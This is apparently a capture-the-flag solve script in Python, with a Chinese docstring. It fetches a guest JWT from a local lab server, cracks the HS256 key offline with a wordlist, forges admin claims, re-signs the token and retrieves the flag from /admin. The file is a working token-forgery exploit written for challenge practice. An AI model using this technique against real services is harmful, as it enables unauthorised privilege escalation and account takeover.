#!/usr/bin/env python3
"""解題側：拿 guest token → 用字典離線爆破 HS256 金鑰（不用打伺服器）→ 改 role=admin 重簽 → /admin。
用法：solve.py http://127.0.0.1:8010 [wordlist]"""
import base64, hashlib, hmac, json, re, sys, urllib.request
from pathlib import Path

base = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8010").rstrip("/")
wl = Path(sys.argv[2] if len(sys.argv) > 2 else Path(__file__).parent / "dist/wordlist.txt")
b64u = lambda b: base64.urlsafe_b64encode(b).rstrip(b"=").decode()
unb64u = lambda s: base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

resp = urllib.request.urlopen(base + "/login", timeout=5)
tok = re.search(r"session=([^;]+)", resp.headers["Set-Cookie"]).group(1)
h, p, s = tok.split(".")
print(f"[solve] header={unb64u(h)} payload={unb64u(p)}", file=sys.stderr)

key = next(w for w in wl.read_text().split()
           if b64u(hmac.new(w.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()) == s)
print(f"[solve] cracked key = {key!r}", file=sys.stderr)

claims = json.loads(unb64u(p)) | {"user": "admin", "role": "admin"}
p2 = b64u(json.dumps(claims, separators=(",", ":")).encode())
s2 = b64u(hmac.new(key.encode(), f"{h}.{p2}".encode(), hashlib.sha256).digest())
req = urllib.request.Request(base + "/admin", headers={"Cookie": f"session={h}.{p2}.{s2}"})
print(re.search(r"FORGE\{[^}]+\}", urllib.request.urlopen(req, timeout=5).read().decode()).group(0))
